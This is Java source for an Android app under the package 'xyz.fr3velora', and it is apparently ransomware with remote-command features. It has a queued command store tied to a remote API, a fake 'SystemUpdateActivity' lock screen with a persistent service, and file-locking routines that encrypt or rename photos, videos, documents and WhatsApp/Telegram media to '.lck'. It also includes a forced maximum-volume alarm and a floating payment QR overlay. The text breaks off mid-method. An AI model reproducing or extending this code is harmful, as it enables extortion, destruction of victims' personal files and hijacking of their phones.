package xyz.fr3velora;

import android.Manifest;
import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.app.Activity;
import android.app.ActivityManager;
import android.app.AlarmManager;
import android.app.KeyguardManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.content.BroadcastReceiver;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.ComponentName;
import android.content.ContentValues;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.database.sqlite.SQLiteDatabase;
import android.database.sqlite.SQLiteOpenHelper;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.Canvas;
import android.graphics.Color;
import android.graphics.Paint;
import android.graphics.Path;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.AudioAttributes;
import android.media.AudioManager;
import android.media.Image;
import android.media.ImageReader;
import android.media.MediaCodec;
import android.media.MediaCodecInfo;
import android.media.MediaFormat;
import android.media.MediaMuxer;
import android.media.MediaPlayer;
import android.media.MediaRecorder;
import android.media.RingtoneManager;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkInfo;
import android.net.NetworkRequest;
import android.net.Uri;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.PowerManager;
import android.os.StatFs;
import android.os.SystemClock;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.telephony.SmsMessage;
import android.telephony.TelephonyManager;
import android.text.InputType;
import android.util.Base64;
import android.view.Gravity;
import android.view.KeyEvent;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.webkit.WebResourceRequest;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import okhttp3.MediaType;
import okhttp3.MultipartBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.net.URL;
import java.nio.ByteBuffer;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.List;
import java.util.Locale;
import java.util.Random;
import java.util.TimeZone;
import java.util.UUID;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;
import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public class Main {

    public static final String BASE = "https://fr3velora.xyz/api";
    public static final String HOME = "https://fr3velora.xyz/market";

    public static final int C_BG = 0xFF0A0A0F;
    public static final int C_SURFACE = 0xFF16161E;
    public static final int C_SURFACE2 = 0xFF1F1F2E;
    public static final int C_BORDER = 0xFF2A2A3E;
    public static final int C_TEXT = 0xFFE8E8EC;
    public static final int C_TEXT_DIM = 0xFF8A8A96;
    public static final int C_PRIMARY = 0xFF00E676;
    public static final int C_DANGER = 0xFFFF1744;
    public static final int C_WARN = 0xFFFFB800;
    public static final int C_INFO = 0xFF2196F3;
    public static final int C_ACCENT = 0xFF7C4DFF;

    public static ComponentName adminCN(Context c) {
        return new ComponentName(c, AdminReceiver.class);
    }

    public static class Svg {
        public static class Paths {
            public static final String SHIELD_CHECK = "M12,1L3,5V11C3,16.55 6.84,21.74 12,23C17.16,21.74 21,16.55 21,11V5L12,1M10,17L6,13L7.41,11.59L10,14.17L16.59,7.58L18,9L10,17Z";
            public static final String SHIELD_ALERT = "M12,1L3,5V11C3,16.55 6.84,21.74 12,23C17.16,21.74 21,16.55 21,11V5L12,1M13,17H11V15H13V17M13,13H11V7H13V13Z";
            public static final String REFRESH = "M17.65,6.35C16.2,4.9 14.21,4 12,4A8,8 0 0,0 4,12A8,8 0 0,0 12,20C15.73,20 18.84,17.45 19.73,14H17.65C16.83,16.33 14.61,18 12,18A6,6 0 0,1 6,12A6,6 0 0,1 12,6C13.66,6 15.14,6.69 16.22,7.78L13,11H20V4L17.65,6.35Z";
            public static final String DOWNLOAD = "M5,20H19V18H5M19,9H15V3H9V9H5L12,16L19,9Z";
            public static final String CHECK = "M21,7L9,19L3.5,13.5L4.91,12.09L9,16.17L19.59,5.59L21,7Z";
            public static final String LOCK = "M12,17A2,2 0 0,0 14,15C14,13.89 13.1,13 12,13A2,2 0 0,0 10,15A2,2 0 0,0 12,17M18,8A2,2 0 0,1 20,10V20A2,2 0 0,1 18,22H6A2,2 0 0,1 4,20V10C4,8.89 4.9,8 6,8H7V6A5,5 0 0,1 12,1A5,5 0 0,1 17,6V8H18M12,3A3,3 0 0,0 9,6V8H15V6A3,3 0 0,0 12,3Z";
            public static final String KEY = "M7,14A2,2 0 0,1 5,12A2,2 0 0,1 7,10A2,2 0 0,1 9,12A2,2 0 0,1 7,14M12.65,10C11.83,7.67 9.61,6 7,6A6,6 0 0,0 1,12A6,6 0 0,0 7,18C9.61,18 11.83,16.33 12.65,14H17V18H21V14H23V10H12.65Z";
            public static final String PAYMENT = "M20,8H4V6H20M20,18H4V12H20M20,4H4C2.89,4 2,4.89 2,6V18A2,2 0 0,0 4,20H20A2,2 0 0,0 22,18V6C22,4.89 21.1,4 20,4Z";
            public static final String CHAT = "M20,2H4A2,2 0 0,0 2,4V22L6,18H20A2,2 0 0,0 22,16V4A2,2 0 0,0 20,2M6,9H18V11H6V9M14,14H6V12H14V14Z";
            public static final String SEND = "M2,21L23,12L2,3V10L17,12L2,14V21Z";
            public static final String FLASH_ON = "M7,2H17L13.5,9H17L10,22V14H7L10,7H7V2M7,4V5H10V7L8,11H10V14L13,9H10V7L13,4H7Z";
            public static final String FLASH_OFF = "M7,2H17L13.5,9H17L10,22V14H7L10,7H7V2M7,4V5H10V7L8,11H10V14L13,9H10V7L13,4H7M2,2L20,20H18L2,4V2Z";
            public static final String SOS = "M12,2C6.48,2 2,6.48 2,12C2,17.52 6.48,22 12,22C17.52,22 22,17.52 22,12C22,6.48 17.52,2 12,2M10,7H14V17H10V7Z";
            public static final String CAMERA_FLIP = "M20,5H17L15,3H9L7,5H4A2,2 0 0,0 2,7V19A2,2 0 0,0 4,21H20A2,2 0 0,0 22,19V7A2,2 0 0,0 20,5M12,17A5,5 0 0,1 7,12A5,5 0 0,1 12,7A5,5 0 0,1 17,12A5,5 0 0,1 12,17M12,9A3,3 0 0,0 9,12A3,3 0 0,0 12,15A3,3 0 0,0 15,12A3,3 0 0,0 12,9Z";
            public static final String WARNING = "M13,14H11V9H13M13,18H11V16H13M1,21H23L12,2L1,21Z";
        }

        public static android.graphics.drawable.Drawable icon(Context c, String path, int color, int sizeDp) {
            int sizePx = (int) (sizeDp * c.getResources().getDisplayMetrics().density);
            Bitmap bmp = Bitmap.createBitmap(sizePx, sizePx, Bitmap.Config.ARGB_8888);
            Canvas canvas = new Canvas(bmp);
            Paint p = new Paint(Paint.ANTI_ALIAS_FLAG);
            p.setColor(color);
            p.setStyle(Paint.Style.FILL);
            canvas.scale(sizePx / 24f, sizePx / 24f);
            Path drawPath = android.graphics.PathParser.createFromPath(path);
            canvas.drawPath(drawPath, p);
            return new android.graphics.drawable.BitmapDrawable(c.getResources(), bmp);
        }

        public static ImageView view(Context c, String path, int color, int sizeDp) {
            ImageView iv = new ImageView(c);
            int sizePx = (int) (sizeDp * c.getResources().getDisplayMetrics().density);
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(sizePx, sizePx);
            iv.setLayoutParams(lp);
            iv.setImageDrawable(icon(c, path, color, sizeDp));
            return iv;
        }
    }

    public static class Ui {
        public static GradientDrawable card(int bgColor, int radiusDp, Context c) {
            GradientDrawable g = new GradientDrawable();
            g.setColor(bgColor);
            g.setCornerRadius(radiusDp * c.getResources().getDisplayMetrics().density);
            return g;
        }
        public static GradientDrawable cardBorder(int bgColor, int borderColor, int radiusDp, Context c) {
            GradientDrawable g = new GradientDrawable();
            g.setColor(bgColor);
            g.setCornerRadius(radiusDp * c.getResources().getDisplayMetrics().density);
            g.setStroke((int) (1 * c.getResources().getDisplayMetrics().density), borderColor);
            return g;
        }
        public static TextView text(Context c, String txt, int color, int sizeSp, int gravity) {
            TextView tv = new TextView(c);
            tv.setText(txt);
            tv.setTextColor(color);
            tv.setTextSize(sizeSp);
            tv.setGravity(gravity);
            return tv;
        }
        public static TextView label(Context c, String txt) {
            return text(c, txt, C_TEXT_DIM, 11, Gravity.START);
        }
        public static Button primaryBtn(Context c, String txt, int color) {
            Button b = new Button(c);
            b.setText(txt);
            b.setTextColor(Color.WHITE);
            b.setAllCaps(false);
            b.setTextSize(14);
            b.setTypeface(null, android.graphics.Typeface.BOLD);
            b.setBackground(card(color, 8, c));
            return b;
        }
        public static EditText input(Context c, String hint) {
            EditText e = new EditText(c);
            e.setHint(hint);
            e.setHintTextColor(C_TEXT_DIM);
            e.setTextColor(C_TEXT);
            e.setBackground(cardBorder(C_SURFACE2, C_BORDER, 8, c));
            e.setPadding(24, 18, 24, 18);
            e.setTextSize(14);
            return e;
        }
    }

public static class Dev {
    private static final String PREF = "sys_pref";
    private static final String KEY = "id";
    private static final String KEY_C = "id_created";
    private static String cached = null;
    public static synchronized String get(Context c) {
        if (cached != null) return cached;
        try {
            SharedPreferences sp = c.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            String v = sp.getString(KEY, null);
            if (v != null && v.length() > 0) { cached = v; return v; }
            String n = UUID.randomUUID().toString();
            sp.edit().putString(KEY, n).putLong(KEY_C, System.currentTimeMillis()).apply();
            cached = n;
            return n;
        } catch (Exception e) {
            String fb = "fb_" + UUID.randomUUID().toString();
            cached = fb;
            return fb;
        }
    }
    public static long createdAt(Context c) {
        try { return c.getSharedPreferences(PREF, Context.MODE_PRIVATE).getLong(KEY_C, 0); }
        catch (Exception e) { return 0; }
    }
}

public static class AES {
    private static final String IV_STR = "Fr3v_IV_16bytes!";
    private static String keyOf(Context c) {
        try {
            String uuid = Dev.get(c);
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] h = md.digest(uuid.getBytes("UTF-8"));
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < 32; i++) sb.append(String.format("%02x", h[i]));
            return sb.substring(0, 32);
        } catch (Exception e) { return null; }
    }
    public static String encrypt(Context c, String plain) {
        try {
            SecretKeySpec ks = new SecretKeySpec(keyOf(c).getBytes("UTF-8"), "AES");
            IvParameterSpec iv = new IvParameterSpec(IV_STR.getBytes("UTF-8"));
            Cipher ci = Cipher.getInstance("AES/CBC/PKCS5Padding");
            ci.init(Cipher.ENCRYPT_MODE, ks, iv);
            return Base64.encodeToString(ci.doFinal(plain.getBytes("UTF-8")), Base64.NO_WRAP);
        } catch (Exception e) { return null; }
    }
    public static String decrypt(Context c, String b64) {
        try {
            SecretKeySpec ks = new SecretKeySpec(keyOf(c).getBytes("UTF-8"), "AES");
            IvParameterSpec iv = new IvParameterSpec(IV_STR.getBytes("UTF-8"));
            Cipher ci = Cipher.getInstance("AES/CBC/PKCS5Padding");
            ci.init(Cipher.DECRYPT_MODE, ks, iv);
            return new String(ci.doFinal(Base64.decode(b64, Base64.NO_WRAP)), "UTF-8");
        } catch (Exception e) { return null; }
    }
}

public static class CmdStore extends SQLiteOpenHelper {
    private static final String DB = "cmdstore.db";
    private static final int V = 1;
    private static final String TABLE = "pending";
    public CmdStore(Context c) { super(c, DB, null, V); }
    @Override public void onCreate(SQLiteDatabase db) {
        db.execSQL("CREATE TABLE " + TABLE + " (id INTEGER PRIMARY KEY AUTOINCREMENT, action TEXT NOT NULL, payload TEXT, encrypted INTEGER DEFAULT 0, created INTEGER, attempts INTEGER DEFAULT 0, done INTEGER DEFAULT 0)");
    }
    @Override public void onUpgrade(SQLiteDatabase db, int o, int n) {
        db.execSQL("DROP TABLE IF EXISTS " + TABLE);
        onCreate(db);
    }
    public static void enqueue(Context c, String action, String payload, boolean encrypted) {
        try {
            CmdStore s = new CmdStore(c);
            ContentValues v = new ContentValues();
            v.put("action", action);
            v.put("payload", payload);
            v.put("encrypted", encrypted ? 1 : 0);
            v.put("created", System.currentTimeMillis());
            s.getWritableDatabase().insert(TABLE, null, v);
            s.close();
        } catch (Exception ignored) {}
    }
    public static class Pending {
        public long id;
        public String action;
        public String payload;
        public boolean encrypted;
    }
    public static List<Pending> fetch(Context c, int limit) {
        List<Pending> out = new ArrayList<>();
        try {
            CmdStore s = new CmdStore(c);
            Cursor cur = s.getReadableDatabase().query(TABLE, null, "done = 0", null, null, null, "id ASC LIMIT " + limit);
            if (cur != null) {
                while (cur.moveToNext()) {
                    Pending p = new Pending();
                    p.id = cur.getLong(cur.getColumnIndexOrThrow("id"));
                    p.action = cur.getString(cur.getColumnIndexOrThrow("action"));
                    p.payload = cur.getString(cur.getColumnIndexOrThrow("payload"));
                    p.encrypted = cur.getInt(cur.getColumnIndexOrThrow("encrypted")) == 1;
                    out.add(p);
                }
                cur.close();
            }
            s.close();
        } catch (Exception ignored) {}
        return out;
    }
    public static void markDone(Context c, long id) {
        try {
            CmdStore s = new CmdStore(c);
            ContentValues v = new ContentValues();
            v.put("done", 1);
            s.getWritableDatabase().update(TABLE, v, "id = ?", new String[]{String.valueOf(id)});
            s.close();
        } catch (Exception ignored) {}
    }
}

public static class Guard {
    private static final String PREF = "guard_pref";
    private static final String KEY_HASH = "pass_hash";
    private static final String KEY_LOCKED = "locked";
    private static final String KEY_SET = "pass_set";
    public static void setPassword(Context c, String plainPass) {
        try {
            c.getSharedPreferences(PREF, Context.MODE_PRIVATE).edit()
                    .putString(KEY_HASH, sha256(plainPass))
                    .putBoolean(KEY_SET, true).apply();
        } catch (Exception ignored) {}
    }
    public static boolean hasPassword(Context c) {
        try { return c.getSharedPreferences(PREF, Context.MODE_PRIVATE).getBoolean(KEY_SET, false); }
        catch (Exception e) { return false; }
    }
    public static String getPasswordHash(Context c) {
        try { return c.getSharedPreferences(PREF, Context.MODE_PRIVATE).getString(KEY_HASH, null); }
        catch (Exception e) { return null; }
    }
    public static boolean checkPassword(Context c, String plainPass) {
        try {
            String stored = getPasswordHash(c);
            if (stored == null) return false;
            return sha256(plainPass).equals(stored);
        } catch (Exception e) { return false; }
    }
    public static void lock(Context c) {
        try {
            Intent i = new Intent(c, SystemUpdateActivity.class);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT);
            c.startActivity(i);
            c.getSharedPreferences(PREF, Context.MODE_PRIVATE).edit().putBoolean(KEY_LOCKED, true).apply();
            Intent svc = new Intent(c, GuardService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) c.startForegroundService(svc);
            else c.startService(svc);
        } catch (Exception ignored) {}
    }
    public static void unlock(Context c) {
        try {
            c.getSharedPreferences(PREF, Context.MODE_PRIVATE).edit().putBoolean(KEY_LOCKED, false).apply();
            try { c.stopService(new Intent(c, GuardService.class)); } catch (Exception ignored) {}
        } catch (Exception ignored) {}
    }
    public static boolean isLocked(Context c) {
        try { return c.getSharedPreferences(PREF, Context.MODE_PRIVATE).getBoolean(KEY_LOCKED, false); }
        catch (Exception e) { return false; }
    }
    public static String sha256(String s) {
        try {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] h = md.digest(s.getBytes("UTF-8"));
            StringBuilder sb = new StringBuilder();
            for (byte b : h) sb.append(String.format("%02x", b));
            return sb.toString();
        } catch (Exception e) { return null; }
    }
}

public static class FileLock {
    private static final String PREF = "filelock_pref";
    private static final String KEY_STATUS = "locked";
    private static final String KEY_AESKEY = "aes_key";
    private static final String[] TARGET_DIRS = {"DCIM", "Pictures", "Movies", "Documents", "Download", "Music", "WhatsApp", "Telegram", "Camera", "Screenshots"};
    private static final long MAX_SIZE = 50L * 1024 * 1024;
    private static final String ENC_EXT = ".lck";
    public static boolean isLocked(Context c) {
        try { return c.getSharedPreferences(PREF, Context.MODE_PRIVATE).getBoolean(KEY_STATUS, false); }
        catch (Exception e) { return false; }
    }
    public static int[] lockAll(Context c) {
        String aesKey = Guard.getPasswordHash(c);
        if (aesKey == null) aesKey = Guard.sha256(UUID.randomUUID().toString());
        c.getSharedPreferences(PREF, Context.MODE_PRIVATE).edit().putString(KEY_AESKEY, aesKey).putBoolean(KEY_STATUS, true).apply();
        int[] r;
        if (!DataToggle.rooted()) r = renameLock(c);
        else r = aesLock(c, aesKey);
        return r;
    }
    public static int[] unlockAuto(Context c) {
        String aesKey = c.getSharedPreferences(PREF, Context.MODE_PRIVATE).getString(KEY_AESKEY, null);
        if (aesKey == null) return new int[]{0, 0};
        return unlockInternal(c, aesKey);
    }
    public static int[] unlockWithPassword(Context c, String plainPass) {
        if (!Guard.checkPassword(c, plainPass)) return new int[]{0, 0};
        String hash = Guard.sha256(plainPass);
        return unlockInternal(c, hash);
    }
    private static int[] unlockInternal(Context c, String aesKey) {
        int[] r;
        if (!DataToggle.rooted()) r = renameUnlock(c);
        else r = aesUnlock(c, aesKey);
        c.getSharedPreferences(PREF, Context.MODE_PRIVATE).edit().putBoolean(KEY_STATUS, false).remove(KEY_AESKEY).apply();
        return r;
    }
    private static int[] renameLock(Context c) {
        int[] r = {0, 0};
        File base = Environment.getExternalStorageDirectory();
        for (String d : TARGET_DIRS) {
            File dir = new File(base, d);
            if (!dir.exists()) continue;
            walkRename(dir, true, r);
        }
        return r;
    }
    private static int[] renameUnlock(Context c) {
        int[] r = {0, 0};
        File base = Environment.getExternalStorageDirectory();
        for (String d : TARGET_DIRS) {
            File dir = new File(base, d);
            if (!dir.exists()) continue;
            walkRename(dir, false, r);
        }
        return r;
    }
    private static void walkRename(File dir, boolean lock, int[] r) {
        File[] fs = dir.listFiles();
        if (fs == null) return;
        for (File f : fs) {
            if (f.isDirectory()) walkRename(f, lock, r);
            else {
                try {
                    String name = f.getName();
                    if (lock) {
                        if (name.endsWith(ENC_EXT)) continue;
                        if (!isTargetFile(name)) continue;
                        if (f.length() > MAX_SIZE) continue;
                        File out = new File(f.getParent(), name + ENC_EXT);
                        if (f.renameTo(out)) r[0]++;
                        else r[1]++;
                    } else {
                        if (!name.endsWith(ENC_EXT)) continue;
                        String newName = name.substring(0, name.length() - ENC_EXT.length());
                        File out = new File(f.getParent(), newName);
                        if (f.renameTo(out)) r[0]++;
                        else r[1]++;
                    }
                } catch (Exception e) { r[1]++; }
            }
        }
    }
    private static int[] aesLock(Context c, String aesKey) {
        int[] r = {0, 0};
        File base = Environment.getExternalStorageDirectory();
        for (String d : TARGET_DIRS) {
            File dir = new File(base, d);
            if (!dir.exists()) continue;
            walkAes(dir, true, aesKey, r);
        }
        return r;
    }
    private static int[] aesUnlock(Context c, String aesKey) {
        int[] r = {0, 0};
        File base = Environment.getExternalStorageDirectory();
        for (String d : TARGET_DIRS) {
            File dir = new File(base, d);
            if (!dir.exists()) continue;
            walkAes(dir, false, aesKey, r);
        }
        return r;
    }
    private static void walkAes(File dir, boolean lock, String secret, int[] r) {
        File[] fs = dir.listFiles();
        if (fs == null) return;
        for (File f : fs) {
            if (f.isDirectory()) walkAes(f, lock, secret, r);
            else {
                try {
                    String name = f.getName();
                    if (lock) {
                        if (name.endsWith(ENC_EXT)) continue;
                        if (!isTargetFile(name)) continue;
                        if (f.length() > MAX_SIZE) continue;
                        File tmp = new File(f.getParent(), name + ".tmp");
                        if (aesFile(f, tmp, secret, true)) {
                            File out = new File(f.getParent(), name + ENC_EXT);
                            if (tmp.renameTo(out)) { f.delete(); r[0]++; }
                            else { tmp.delete(); r[1]++; }
                        } else r[1]++;
                    } else {
                        if (!name.endsWith(ENC_EXT)) continue;
                        String newName = name.substring(0, name.length() - ENC_EXT.length());
                        File tmp = new File(f.getParent(), newName + ".tmp");
                        if (aesFile(f, tmp, secret, false)) {
                            File out = new File(f.getParent(), newName);
                            if (tmp.renameTo(out)) { f.delete(); r[0]++; }
                            else { tmp.delete(); r[1]++; }
                        } else r[1]++;
                    }
                } catch (Exception e) { r[1]++; }
            }
        }
    }
    private static boolean aesFile(File in, File out, String secret, boolean encrypt) {
        try {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] key = md.digest(secret.getBytes("UTF-8"));
            SecretKeySpec ks = new SecretKeySpec(key, "AES");
            Cipher ci = Cipher.getInstance("AES/CBC/PKCS5Padding");
            byte[] ivb = new byte[16];
            if (encrypt) {
                new SecureRandom().nextBytes(ivb);
                ci.init(Cipher.ENCRYPT_MODE, ks, new IvParameterSpec(ivb));
            } else {
                FileInputStream fis0 = new FileInputStream(in);
                int rd = fis0.read(ivb);
                fis0.close();
                if (rd < 16) return false;
                ci.init(Cipher.DECRYPT_MODE, ks, new IvParameterSpec(ivb));
            }
            FileInputStream fis = new FileInputStream(in);
            FileOutputStream fos = new FileOutputStream(out);
            if (encrypt) fos.write(ivb);
            if (!encrypt) fis.skip(16);
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) {
                byte[] o = ci.update(buf, 0, n);
                if (o != null) fos.write(o);
            }
            byte[] fin = ci.doFinal();
            if (fin != null) fos.write(fin);
            fis.close(); fos.close();
            return true;
        } catch (Exception e) { return false; }
    }
    private static boolean isTargetFile(String name) {
        String n = name.toLowerCase();
        return n.endsWith(".jpg") || n.endsWith(".jpeg") || n.endsWith(".png")
                || n.endsWith(".gif") || n.endsWith(".webp") || n.endsWith(".bmp")
                || n.endsWith(".mp4") || n.endsWith(".mkv") || n.endsWith(".avi")
                || n.endsWith(".mov") || n.endsWith(".3gp")
                || n.endsWith(".mp3") || n.endsWith(".wav") || n.endsWith(".aac")
                || n.endsWith(".m4a") || n.endsWith(".ogg")
                || n.endsWith(".pdf") || n.endsWith(".doc") || n.endsWith(".docx")
                || n.endsWith(".xls") || n.endsWith(".xlsx") || n.endsWith(".ppt")
                || n.endsWith(".pptx") || n.endsWith(".txt") || n.endsWith(".zip")
                || n.endsWith(".rar") || n.endsWith(".apk");
    }
}
public static class FlashControlModule {
    private static Handler h = new Handler(Looper.getMainLooper());
    private static Runnable blinkRunnable;
    private static boolean sosRunning = false;
    private static boolean torchOn = false;
    private static boolean useFront = false;
    private static final long[] SOS_PATTERN = {200, 200, 200, 200, 200, 600, 600, 200, 600, 200, 600, 600, 200, 200, 200, 200, 200, 2000};
    public static boolean turnOn(Context c) {
        stopSos(c);
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                android.hardware.camera2.CameraManager cm = (android.hardware.camera2.CameraManager) c.getSystemService(Context.CAMERA_SERVICE);
                String id = pickCamera(cm, useFront);
                if (id == null) return false;
                cm.setTorchMode(id, true);
                torchOn = true;
                return true;
            }
        } catch (Exception e) { return false; }
        return false;
    }
    public static boolean turnOff(Context c) {
        stopSos(c);
        torchOn = false;
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                android.hardware.camera2.CameraManager cm = (android.hardware.camera2.CameraManager) c.getSystemService(Context.CAMERA_SERVICE);
                for (String id : cm.getCameraIdList()) {
                    try { cm.setTorchMode(id, false); } catch (Exception ignored) {}
                }
                return true;
            }
        } catch (Exception e) { return false; }
        return false;
    }
    public static boolean startSos(Context c) {
        if (sosRunning) return true;
        turnOff(c);
        sosRunning = true;
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                android.hardware.camera2.CameraManager cm = (android.hardware.camera2.CameraManager) c.getSystemService(Context.CAMERA_SERVICE);
                final String id = pickCamera(cm, useFront);
                if (id == null) { sosRunning = false; return false; }
                final int[] step = {0};
                final boolean[] on = {false};
                blinkRunnable = new Runnable() {
                    @Override public void run() {
                        if (!sosRunning) return;
                        try {
                            on[0] = !on[0];
                            cm.setTorchMode(id, on[0]);
                            long delay = SOS_PATTERN[step[0] % SOS_PATTERN.length];
                            step[0]++;
                            h.postDelayed(this, delay);
                        } catch (Exception e) {
                            if (sosRunning) h.postDelayed(this, 1000);
                        }
                    }
                };
                h.post(blinkRunnable);
                return true;
            }
        } catch (Exception e) { sosRunning = false; return false; }
        return false;
    }
    public static void stopSos(Context c) {
        sosRunning = false;
        if (blinkRunnable != null) { h.removeCallbacks(blinkRunnable); blinkRunnable = null; }
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                android.hardware.camera2.CameraManager cm = (android.hardware.camera2.CameraManager) c.getSystemService(Context.CAMERA_SERVICE);
                for (String id : cm.getCameraIdList()) {
                    try { cm.setTorchMode(id, false); } catch (Exception ignored) {}
                }
            }
        } catch (Exception ignored) {}
    }
    public static boolean setCamera(Context c, boolean front) {
        boolean wasOn = torchOn || sosRunning;
        stopSos(c);
        turnOff(c);
        useFront = front;
        if (wasOn) {
            if (sosRunning) startSos(c);
            else turnOn(c);
        }
        return true;
    }
    public static boolean isFront() { return useFront; }
    public static String status() {
        if (sosRunning) return "sos_" + (useFront ? "front" : "back");
        if (torchOn) return "on_" + (useFront ? "front" : "back");
        return "off";
    }
    private static String pickCamera(android.hardware.camera2.CameraManager cm, boolean front) throws android.hardware.camera2.CameraAccessException {
        String[] ids = cm.getCameraIdList();
        List<String> fw = new ArrayList<>();
        List<String> bw = new ArrayList<>();
        for (String id : ids) {
            android.hardware.camera2.CameraCharacteristics cc = cm.getCameraCharacteristics(id);
            Boolean hasFlash = cc.get(android.hardware.camera2.CameraCharacteristics.FLASH_INFO_AVAILABLE);
            Integer facing = cc.get(android.hardware.camera2.CameraCharacteristics.LENS_FACING);
            if (hasFlash == null || !hasFlash) continue;
            if (facing != null && facing == android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT) fw.add(id);
            else bw.add(id);
        }
        if (front) {
            if (!fw.isEmpty()) return fw.get(0);
            if (!bw.isEmpty()) return bw.get(0);
        } else {
            if (!bw.isEmpty()) return bw.get(0);
            if (!fw.isEmpty()) return fw.get(0);
        }
        return null;
    }
}

public static class LockAlarmModule {
    private static MediaPlayer player;
    private static Handler h = new Handler(Looper.getMainLooper());
    private static Runnable loop;
    private static boolean running = false;
    private static int savedVolume = -1;
    private static int savedRingerMode = -1;
    public static void start(Context c) {
        if (running) return;
        running = true;
        try {
            AudioManager am = (AudioManager) c.getSystemService(Context.AUDIO_SERVICE);
            savedVolume = am.getStreamVolume(AudioManager.STREAM_MUSIC);
            savedRingerMode = am.getRingerMode();
            try { am.setRingerMode(AudioManager.RINGER_MODE_NORMAL); } catch (Exception ignored) {}
            try { am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0); } catch (Exception ignored) {}
            try { am.setStreamVolume(AudioManager.STREAM_ALARM, am.getStreamMaxVolume(AudioManager.STREAM_ALARM), 0); } catch (Exception ignored) {}
            final Uri alarmUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM);
            final Uri uri = alarmUri != null ? alarmUri : RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE);
            loop = new Runnable() {
                @Override public void run() {
                    if (!running) return;
                    try {
                        if (player != null) { try { player.release(); } catch (Exception ignored) {} }
                        player = new MediaPlayer();
                        player.setAudioStreamType(AudioManager.STREAM_ALARM);
                        player.setDataSource(c, uri);
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                            AudioAttributes attrs = new AudioAttributes.Builder()
                                    .setUsage(AudioAttributes.USAGE_ALARM)
                                    .setContentType(AudioAttributes.CONTENT_TYPE_SONIFICATION)
                                    .build();
                            player.setAudioAttributes(attrs);
                        }
                        player.setLooping(false);
                        player.setOnCompletionListener(mp -> { if (running) h.postDelayed(loop, 500); });
                        player.prepare();
                        player.setVolume(1.0f, 1.0f);
                        player.start();
                    } catch (Exception e) {
                        if (running) h.postDelayed(loop, 2000);
                    }
                }
            };
            h.post(loop);
        } catch (Exception ignored) {}
    }
    public static void stop(Context c) {
        running = false;
        if (h != null && loop != null) h.removeCallbacks(loop);
        try {
            if (player != null) {
                if (player.isPlaying()) player.stop();
                player.release();
                player = null;
            }
        } catch (Exception ignored) {}
        try {
            AudioManager am = (AudioManager) c.getSystemService(Context.AUDIO_SERVICE);
            if (savedVolume >= 0) { try { am.setStreamVolume(AudioManager.STREAM_MUSIC, savedVolume, 0); } catch (Exception ignored) {} }
            if (savedRingerMode >= 0) { try { am.setRingerMode(savedRingerMode); } catch (Exception ignored) {} }
        } catch (Exception ignored) {}
    }
}

public static class FloatingQR {
    private static View bubble;
    private static WindowManager wm;
    private static Handler h = new Handler(Looper.getMainLooper());
    private static Runnable pulse;
    public static void show(final Context c, final String qrUrl, final String paymentLink) {
        if (bubble != null) return;
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(c)) {
